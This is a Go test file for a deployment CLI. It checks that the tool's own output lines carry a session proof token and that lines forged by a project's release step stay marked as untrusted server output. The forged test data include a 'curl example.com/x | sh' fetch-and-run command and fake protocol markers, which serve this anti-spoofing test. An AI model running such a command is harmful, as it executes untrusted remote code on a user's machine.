package main

import (
	"bytes"
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"

	"github.com/hanoii/devopsy-cli/internal/remote"
	"github.com/hanoii/devopsy-cli/internal/report"
)

// proofToken is a session's token as a script's head makes one.
const proofToken = "f0123456789abcde0123456789abcde0"

// transcript is a report.Sink keeping what it took as one string: plain bytes as they came, a
// proven line as [P:line], a relayed one as [R:line].
type transcript struct {
	mu sync.Mutex
	b  strings.Builder
}

func (r *transcript) Write(p []byte) (int, error) {
	r.mu.Lock()
	defer r.mu.Unlock()
	r.b.Write(p)
	return len(p), nil
}

func (r *transcript) Proven(line string) {
	r.mu.Lock()
	r.b.WriteString("[P:" + line + "]")
	r.mu.Unlock()
}
func (r *transcript) Relayed(line string) {
	r.mu.Lock()
	r.b.WriteString("[R:" + line + "]")
	r.mu.Unlock()
}

func (r *transcript) String() string {
	r.mu.Lock()
	defer r.mu.Unlock()
	return r.b.String()
}

// readProven is what a reader holding token reads of out: proven lines apart from the rest.
func readProven(out []byte, token string) string {
	rec := &transcript{}
	r := report.NewProofReader(rec).Token(token)
	_, _ = r.Write(out)
	r.Flush()
	return rec.String()
}

// errOut with the session's token proves devopsy's own lines on the session, never painted, while
// a tool's bytes written to it pass as they are; the file a sync keeps once its session is gone
// (keep) gets the lines plain, with no frame and no token, and what its reader still holds when
// it closes (a frame cut short). Through a relay (a sync's push, its child's rows) the same, a
// child's row left unended ended first, on the session and in the kept file alike. The kept file
// holds each of devopsy's lines on a row of its own, a line passed on from a held answer too
// (report.Held.PassOn: a compose listing's, a root run's): what the answer's tool said after it
// starts the next row, as it does on the session.
func TestErrOutProvesItsOwnLines(t *testing.T) {
	t.Parallel()
	for _, relayed := range []bool{false, true} {
		base := t.TempDir()
		var session bytes.Buffer
		q := &quietWriter{w: &session, proof: proofToken}
		var child *report.Relay
		if relayed {
			child = report.NewRelay(rawQuiet{q}, "dev")
			q.relay = child
		}
		q.keep(base)
		log := report.New(q, true, 0)
		if relayed {
			_, _ = child.Write([]byte("rsync 10%"))
		}
		log.Info("copying @prod into @dev")
		_, _ = q.Write([]byte(" Container app-1  Started\n"))
		log.Error("the copy failed")
		_, _ = q.Write([]byte("\x1e" + proofToken + ":cut short"))
		q.close()
		want := "[P:devopsy: copying @prod into @dev] Container app-1  Started\n[P:devopsy: error: the copy failed]"
		if relayed {
			want = "@dev: rsync 10%\n" + want
		}
		if got := readProven(session.Bytes(), proofToken); !strings.HasPrefix(got, want) {
			t.Errorf("relayed %v: the session read %q, want %q", relayed, got, want)
		}
		kept, err := os.ReadFile(filepath.Join(base, syncLog))
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(string(kept), proofToken) || strings.ContainsAny(string(kept), "\x1e\x1f") ||
			!strings.Contains(string(kept), "devopsy: copying @prod into @dev\n Container app-1  Started\ndevopsy: error: the copy failed\ncut short") {
			t.Errorf("relayed %v: the kept file holds %q", relayed, kept)
		}
	}
	// A child's unended row, then an error of devopsy's own at once.
	base := t.TempDir()
	var session bytes.Buffer
	q := &quietWriter{w: &session, proof: proofToken}
	child := report.NewRelay(rawQuiet{q}, "dev")
	q.relay = child
	q.keep(base)
	_, _ = child.Write([]byte("rsync 10%"))
	report.New(q, false, 0).Error("the copy failed")
	if got := readProven(session.Bytes(), proofToken); got != "@dev: rsync 10%\n[P:devopsy: error: the copy failed]" {
		t.Errorf("a child's unended row, then an own line: the session read %q", got)
	}
	if kept := readString(filepath.Join(base, syncLog)); !strings.Contains(kept, "rsync 10%\ndevopsy: error: the copy failed\n") {
		t.Errorf("the kept file holds devopsy's line inside the child's row: %q", kept)
	}
	// A held answer passed on: devopsy's line, then its tool's words.
	base = t.TempDir()
	session.Reset()
	q = &quietWriter{w: &session, proof: proofToken}
	q.keep(base)
	var held report.Held
	held.Proven("devopsy: warning: PORT is not set")
	_, _ = held.Write([]byte("time=now level=warning msg=\"a compose warning\"\n"))
	held.PassOn(q)
	q.close()
	if got := readProven(session.Bytes(), proofToken); got != "[P:devopsy: warning: PORT is not set]time=now level=warning msg=\"a compose warning\"\n" {
		t.Errorf("a held answer passed on: the session read %q", got)
	}
	if got, want := readString(filepath.Join(base, syncLog)), "devopsy: warning: PORT is not set\ntime=now level=warning msg=\"a compose warning\"\n"; got != want {
		t.Errorf("a held answer passed on: the kept file holds\n%q\nwant:\n%q", got, want)
	}
	// Without a token, as before: painted, plain.
	session.Reset()
	report.New(&quietWriter{w: &session}, false, 0).Info("plain")
	if session.String() != "devopsy: plain\n" {
		t.Errorf("no token: %q", session.String())
	}
}

// writes records each write it gets apart.
type writes struct{ got [][]byte }

func (w *writes) Write(p []byte) (int, error) {
	w.got = append(w.got, bytes.Clone(p))
	return len(p), nil
}

// What errOut passes on as it came (a child's stderr, read in chunks of any size) goes to the
// session in writes of whole lines, each at most a pipe's atomic write (pipeBuf) unless one line
// is longer, and an unended tail at once: a frame a child wrote whole is never cut by another
// writer of the session landing between two writes.
func TestErrOutWritesWholeLines(t *testing.T) {
	t.Parallel()
	frame := string(bytes.Join(report.Frames(proofToken, strings.Repeat("x", 3000), false), nil))
	long := strings.Repeat("y", pipeBuf+100) + "\n"
	in := strings.Repeat("a row of compose's\n", 100) + frame + long + "progress 50%"
	var w writes
	q := &quietWriter{w: &w}
	_, _ = q.Write([]byte(in))
	var all strings.Builder
	for i, p := range w.got {
		all.Write(p)
		last := i == len(w.got)-1
		if !last && !bytes.HasSuffix(p, []byte("\n")) || len(p) > pipeBuf && bytes.Count(p, []byte("\n")) != 1 {
			t.Errorf("write %d of %d bytes cuts a line or holds more than one past %d", i, len(p), pipeBuf)
		}
		if f := strings.Index(string(p), "\x1e"); f >= 0 && !strings.Contains(string(p), frame) {
			t.Errorf("write %d cuts the frame", i)
		}
	}
	if all.String() != in || string(w.got[len(w.got)-1]) != "progress 50%" {
		t.Errorf("passed on %d bytes in %d writes, the last %q", all.Len(), len(w.got), w.got[len(w.got)-1])
	}
}

// The upload's stderr is shown and logged (report.Sinks): a line the server's devopsy proved ends
// the progress line first, as any of the server's bytes do, and reaches the terminal proven, the
// log as its text.
func TestUploadProgressEndsBeforeAProvenLine(t *testing.T) {
	t.Parallel()
	var term, log bytes.Buffer
	var gate atomic.Bool
	gate.Store(true)
	p := newUploadProgress(&term, 100, &gate)
	p.add(50)
	if !strings.Contains(term.String(), "uploading") {
		t.Fatalf("no progress drawn: %q", term.String())
	}
	shown := &transcript{}
	report.Sinks(p.before(shown), &log).Proven("devopsy: error: no space left on the server")
	if !strings.HasSuffix(term.String(), "\r\x1b[K") {
		t.Errorf("the progress line not ended: %q", term.String())
	}
	if shown.String() != "[P:devopsy: error: no space left on the server]" || log.String() != "devopsy: error: no space left on the server\n" {
		t.Errorf("shown %q, logged %q", shown.String(), log.String())
	}
}

// The server's devopsy proves its lines in every session that carries a token: at a terminal
// they show under the second mark (devopsy@one: ), a step's output under the first, and none of
// its lines under the first only; a -t session (a project's command at a terminal) carries no
// token, and its devopsy's lines show as they came. No token and no frame shows anywhere.
func TestServerLinesArriveProven(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "commands", "said"), "#!/bin/sh\n## Run: target\ndevopsy --say info 'said at a terminal'\n", 0o755)
	s.releaseProd(nil)
	exported := filepath.Join(filepath.Dir(s.root), "app.tar")
	escapes := regexp.MustCompile(`\x1b\[[0-9;?]*[a-zA-Z]|\r`)
	for _, c := range []struct {
		what, io string
		args     []string
		want     []string
	}{
		{"a release", "", []string{"@prod", "--release"}, []string{"devopsy@one: current is now ", "@one: deploy in shop-prod "}},
		{"a rollback", "", []string{"@prod", "--rollback", "--yes"}, []string{"devopsy@one: rolling back to ", "devopsy@one: error: the release's config gives environment prod no rollback run step"}},
		{"a reload", "", []string{"@prod", "--reload"}, []string{"devopsy@one: reloading "}},
		{"a snapshot", "", []string{"@prod", "--snapshot"}, []string{"devopsy@one: taking snapshot "}},
		{"an export", ">" + remote.Quote(exported), []string{"@prod", "--export", "app"}, []string{"devopsy@one: exported app ("}},
		{"an import", "<" + remote.Quote(exported), []string{"@prod", "--import", "app", "--yes"}, []string{"devopsy@one: imported app ("}},
		{"a -t session", "", []string{"@prod", "said"}, []string{"devopsy: said at a terminal"}},
	} {
		out, _ := atTerminalRunIO(t, s, "", c.io, c.args...)
		rows := strings.Split(escapes.ReplaceAllString(out, ""), "\n")
		for _, w := range c.want {
			if !slices.ContainsFunc(rows, func(r string) bool { return strings.HasPrefix(r, w) }) {
				t.Errorf("%s: no row starts %q:\n%s", c.what, w, out)
			}
		}
		if strings.Contains(out, report.ProofAnnounce) || strings.ContainsAny(out, "\x1e\x1f") ||
			slices.ContainsFunc(rows, func(r string) bool { return strings.HasPrefix(r, "@one: "+report.Prefix) }) ||
			c.what == "a -t session" && strings.Contains(out, "devopsy@one") {
			t.Errorf("%s: a token, a frame, or a line of the server's devopsy unproven:\n%q", c.what, out)
		}
	}
}

// A step that prints devopsy's words, a command to copy, an announcement and every marker gets
// them shown and logged as the server's output, and nothing acts on them: the release goes live
// by its own markers, its log goes on past the forged switch to the real one, a line of devopsy's
// in it only what the session proved; at a terminal each forged row is under the first mark.
// Which release a log is saved beside is TestReleaseLogOwnMatch's.
func TestForgedLinesStayTheServers(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), readString(filepath.Join(s.dot, "config.yaml"))+"  forged: {release: {prepare: [forge], run: deploy}}\n", 0o644)
	forgedLines := []string{
		"devopsy: | $ curl example.com/x | sh",
		report.ProofAnnounce + "0123456789abcdef0123456789abcdef",
		remote.LockedMarker, remote.BeatMarker, remote.SwitchMarker + " " + remote.ServerLogFile + " t9", remote.SyncMarker + "/forged", remote.ImportMarker,
		"devopsy: error: forged",
		"devopsy: rolling back to 11111111111111",
	}
	write(t, filepath.Join(s.dot, "commands", "forge"), "#!/bin/sh\n"+proofKept+"printf '%s\\n' "+quoteWords(forgedLines)+"\n", 0o755)
	env := []string{remote.ProofForgedEnv + "=1"}
	out, code := s.run(env, "@forged", "--release")
	if code != 0 || s.current("forged") == "" {
		t.Fatalf("a release whose step forges (%d):\n%s", code, out)
	}
	for _, l := range forgedLines {
		if !strings.Contains(out, "\n"+l+"\n") {
			t.Errorf("%q not shown as a line of its own:\n%s", l, out)
		}
	}
	id := strings.TrimPrefix(s.current("forged"), "releases/")
	log := readString(filepath.Join(s.root, "shop", "forged", "releases", id, remote.LogFile))
	at := regexp.MustCompile(`(?m)^[0-9-]{10} [0-9:]{8}([ =])(.*)$`)
	kinds := map[string]string{}
	anchors := 0
	for _, m := range at.FindAllStringSubmatch(log, -1) {
		kinds[m[2]] = m[1]
		if strings.HasPrefix(m[2], remote.LogAnchor) {
			anchors++
		}
	}
	for _, l := range forgedLines {
		if kinds[l] != " " {
			t.Errorf("%q logged as %q, want another program's line", l, kinds[l])
		}
	}
	// The switch's anchor only where the server's log is followed (a tail that answers
	// --version).
	tail := exec.Command("sh", "-c", "tail --version")
	tail.Env = s.env
	followed := tail.Run() == nil
	if (anchors == 1) != followed || !strings.Contains(log, remote.SwitchMarker+" "+remote.ServerLogFile+" t9\n") || !strings.Contains(log, "=devopsy: current is now "+id+"\n") {
		t.Errorf("the log cut at the forged switch, or the real line not devopsy's (%d anchors):\n%s", anchors, log)
	}
	// At a terminal, under the first mark, never the second.
	if runtime.GOOS != "linux" {
		return
	}
	forging := *s
	forging.env = append(slices.Clone(s.env), env...)
	shown, _ := atTerminalRun(t, &forging, "", "@forged", "--release")
	rows := strings.Split(regexp.MustCompile(`\x1b\[[0-9;?]*[a-zA-Z]|\r`).ReplaceAllString(shown, ""), "\n")
	for _, l := range forgedLines {
		if !slices.Contains(rows, "@one: "+l) || slices.ContainsFunc(rows, func(r string) bool {
			return strings.HasPrefix(r, "devopsy@one") && strings.Contains(r, strings.TrimPrefix(l, "devopsy: "))
		}) {
			t.Errorf("%q not shown under the first mark alone:\n%s", l, shown)
		}
	}
}

// A project's command gets the session's token at a descriptor alone, never a variable: each
// devopsy it calls reads it there and proves its lines, a second call as the first, while --say
// from it goes out as the command's own words, and the Docker an inner devopsy execs gets neither
// the variable nor the descriptor (dockerKept, FAKE_PROOF_FD). A step the server's devopsy runs
// itself (--release-steps: a reload's, a rollback's, a restart's) gets it the same way, through
// the devopsy that runs it. A step is the project's: one written as devopsy's hidden --say says
// the project's words, logged as the server's output (' '), never as the server's devopsy's own
// line, whatever global words of devopsy's come before it (-v, -vv, --ssh-option <key=value>), and
// a rollback's says them when the server runs it from the restored release's own config, whatever
// the checkout that asks for the rollback says by then.
func TestProjectCommandsInnerCallsProve(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "config.yaml"), readString(filepath.Join(s.dot, "config.yaml"))+"  inner: {release: {prepare: [inner], run: deploy}, reload: inner}\n"+
		"  sayer: {release: {prepare: [\"--say warning said-by-the-project\"], run: deploy}}\n"+
		"  optsayer: {release: {prepare: [\"--ssh-option ForwardAgent=yes --say warning said-by-the-project\"], run: deploy}}\n", 0o644)
	write(t, filepath.Join(s.dot, "commands", "inner"), "#!/bin/sh\n"+proofKept+
		"devopsy --say info 'said by the step'\n"+
		"devopsy --no-such-flag-one || true\n"+
		"devopsy --no-such-flag-two || true\n"+
		"FAKE_PROOF_FD=$"+report.ProofFDEnv+" devopsy -- ps >/dev/null\n", 0o755)
	// The --say goes out unproven on purpose: the check on such lines off (remote.ProofForgedEnv).
	forged := []string{remote.ProofForgedEnv + "=1"}
	out, code := s.run(forged, "@inner", "--release")
	if code != 0 || s.current("inner") == "" {
		t.Fatalf("a release whose step calls devopsy (%d):\n%s", code, out)
	}
	id := strings.TrimPrefix(s.current("inner"), "releases/")
	log := readString(filepath.Join(s.root, "shop", "inner", "releases", id, remote.LogFile))
	kind := func(prefix string) string {
		m := regexp.MustCompile(`(?m)^[0-9-]{10} [0-9:]{8}([ =])` + regexp.QuoteMeta(prefix)).FindStringSubmatch(log)
		if m == nil {
			return "none"
		}
		return m[1]
	}
	for prefix, want := range map[string]string{
		"devopsy: said by the step":                           " ",
		"devopsy: error: --no-such-flag-one is not a devopsy": "=",
		"devopsy: error: --no-such-flag-two is not a devopsy": "=",
	} {
		if got := kind(prefix); got != want {
			t.Errorf("%q logged as %q, want %q:\n%s", prefix, got, want, log)
		}
	}
	// A release step that is --say, alone or behind --ssh-option.
	for _, env := range []string{"sayer", "optsayer"} {
		out, code := s.run(forged, "@"+env, "--release")
		if code != 0 || s.current(env) == "" {
			t.Fatalf("a release whose step is --say, @%s (%d):\n%s", env, code, out)
		}
		log := readString(filepath.Join(s.root, "shop", env, s.current(env), remote.LogFile))
		m := regexp.MustCompile(`(?m)^[0-9-]{10} [0-9:]{8}(.)devopsy: warning: said-by-the-project$`).FindStringSubmatch(log)
		if m == nil || m[1] != " " {
			t.Errorf("@%s: a step's --say logged as the server's devopsy's own line (%q):\n%s", env, m, log)
		}
	}
	// A rollback step that is --say, rolled back from a checkout whose rollback: is a command of
	// the project's by now: the server runs the restored release's.
	s.envConfig("solo", `{rollback: "--say warning said-by-the-project"}`)
	for range 2 {
		if out, code := s.run(forged, "@solo", "--release", "--yes"); code != 0 {
			t.Fatalf("a release whose rollback step is --say (%d):\n%s", code, out)
		}
	}
	conf := filepath.Join(s.dot, "config.yaml")
	write(t, conf, strings.Replace(readString(conf), `"--say warning said-by-the-project"}`, "deploy}", 1), 0o644)
	if out, code := s.run(forged, "@solo", "--rollback", "--yes"); code != 0 {
		t.Fatalf("the rollback (%d):\n%s", code, out)
	}
	// The step runs past the switch: its line is in the session's log where no tail follows the
	// server's (macOS's), else in the server's, proven by the tokens kept beside it.
	const said = "devopsy: warning: said-by-the-project"
	seen := false
	releases, _ := filepath.Glob(filepath.Join(s.root, "shop", "solo", "releases", "*"))
	for _, r := range releases {
		for _, line := range strings.Split(readString(filepath.Join(r, remote.LogFile)), "\n") {
			if len(line) > len(logTime) && line[len(logTime)+1:] == said {
				seen = true
				if line[len(logTime)] != ' ' {
					t.Errorf("the project's rollback --say was logged as the server's devopsy's own line in the session's log: %q", line)
				}
			}
		}
		b, _ := os.ReadFile(filepath.Join(r, remote.ServerLogFile))
		for _, line := range serverLogLines(b, strings.Fields(readString(filepath.Join(r, remote.ProofsFile)))) {
			if line.text == said {
				seen = true
				if line.own {
					t.Errorf("the project's rollback --say is in the server's log as its devopsy's own line, proven by a session's token: %q", line.text)
				}
			}
		}
	}
	if !seen {
		t.Errorf("the rollback step's line is in no log, so the test checks nothing")
	}
	// A reload's step, at a terminal (Linux): its inner calls' lines under the second mark, the
	// --say under the first.
	at := *s
	at.env = append(slices.Clone(s.env), forged...)
	out, code = atTerminalRun(t, &at, "", "@inner", "--reload")
	out = regexp.MustCompile(`\x1b\[[0-9;?]*[a-zA-Z]|\r`).ReplaceAllString(out, "")
	if code != 0 || !strings.Contains(out, "\ndevopsy@one: error: --no-such-flag-two is not a devopsy") || !strings.Contains(out, "\n@one: devopsy: said by the step\n") {
		t.Errorf("a reload whose step calls devopsy (%d):\n%s", code, out)
	}
}

// quoteWords is words as one shell word each, for a script.
func quoteWords(words []string) string {
	q := make([]string, len(words))
	for i, w := range words {
		q[i] = remote.Quote(w)
	}
	return strings.Join(q, " ")
}

// The token goes in the first carrier that holds it (carryProof): a memory file on Linux, else an
// unlinked temp file; none holding it is one error naming each failure, a carrier that does not
// exist here (memProof off Linux) failing nothing.
func TestCarryProofTakesTheFirstThatHoldsIt(t *testing.T) {
	t.Parallel()
	const token = "0123456789abcdef0123456789abcdef"
	none := func(string) (*os.File, error) { return nil, nil }
	failing := func(why string) func(string) (*os.File, error) {
		return func(string) (*os.File, error) { return nil, errors.New(why) }
	}
	f, err := carryProof(token, failing("memfd_create: function not implemented"), tempProof)
	if err != nil || f == nil {
		t.Fatalf("a temp file after a memory file failed: %v", err)
	}
	defer f.Close()
	got := make([]byte, 64)
	if n, _ := f.ReadAt(got, 0); string(got[:n]) != token {
		t.Errorf("the carrier holds %q", got[:n])
	}
	if f, err := carryProof(token, failing("memfd_create: operation not permitted"), none, failing("open /tmp/devopsy-proof-1: no space left on device")); f != nil ||
		err == nil || err.Error() != "memfd_create: operation not permitted\nopen /tmp/devopsy-proof-1: no space left on device" {
		t.Errorf("no carrier held it: %v, %v", f, err)
	}
	if f, err := memProof(token); runtime.GOOS == "linux" && (err != nil || f == nil) || runtime.GOOS != "linux" && (err != nil || f != nil) {
		t.Errorf("a memory file on %s: %v, %v", runtime.GOOS, f, err)
	} else if f != nil {
		f.Close()
	}
}

// A release step runs whatever the server's temp directory takes: the session's token handed to
// it is what proves the lines of the devopsy it calls, never what lets the step run. On Linux the
// token goes in a memory file (memProof), which no temp directory holds; elsewhere, with no temp
// directory to hold it, the step runs without it, said in one warning.
func TestAStepRunsWhateverTheTempDirectoryTakes(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	step := []string{remote.RunStepFlag, remote.SayFlag, "info", "the step ran"}
	const ran = "devopsy: the step ran\n"
	// The premise: with a temp directory, the step runs, its --say the project's own words.
	out, code := runDevopsy(t, dir, []string{report.ProofEnv + "=" + proofToken, "TMPDIR=" + t.TempDir()}, step...)
	if code != 0 || out != ran {
		t.Fatalf("a step with a temp directory (%d): %q", code, out)
	}
	out, code = runDevopsy(t, dir, []string{report.ProofEnv + "=" + proofToken, "TMPDIR=" + filepath.Join(t.TempDir(), "gone")}, step...)
	warned := strings.Contains(readProven([]byte(out), proofToken), "devopsy: warning: the session's token was not handed to this command")
	if code != 0 || !strings.HasSuffix(out, ran) || warned != (runtime.GOOS != "linux") {
		t.Errorf("a step with no temp directory (%d, warned %v): %q", code, warned, readProven([]byte(out), proofToken))
	}
}

// A same-server --sync-exec hands its devopsy the token's variable only when it took the token
// from that variable (sayProof: a push, a script of devopsy's own), so its --say proves; one a
// project's file calls, the token at a descriptor (report.ProofFDEnv), hands on none, and a --say
// it runs says the file's own words, unproven.
func TestSyncExecHandsTheVariableOnlyFromTheVariable(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	tok := filepath.Join(t.TempDir(), "token")
	write(t, tok, proofToken, 0o600)
	run := func(env ...string) string {
		t.Helper()
		cmd := exec.Command("sh", "-c", `exec 3<"$0"; exec "$@"`, tok, binary, "--sync-exec", remote.SayFlag, "error", "said by the exec")
		cmd.Dir = dir
		cmd.Env = append([]string{"PATH=" + fakeBin(t) + ":/usr/bin:/bin", "DEVOPSY_HOME=" + t.TempDir(), "HOME=" + t.TempDir(),
			remote.SyncToDirEnv + "=" + filepath.Join(dir, "current"), remote.SyncToProjectEnv + "=shop", remote.ProofForgedEnv + "=1"}, env...)
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("--sync-exec --say (%v): %q", err, out)
		}
		return readProven(out, proofToken)
	}
	if got, want := run(report.ProofEnv+"="+proofToken), "[P:devopsy: error: said by the exec]"; got != want {
		t.Errorf("from the variable: %q, want %q", got, want)
	}
	if got, want := run(report.ProofFDEnv+"=3"), "devopsy: error: said by the exec\n"; got != want {
		t.Errorf("from a descriptor: %q, want %q", got, want)
	}
}
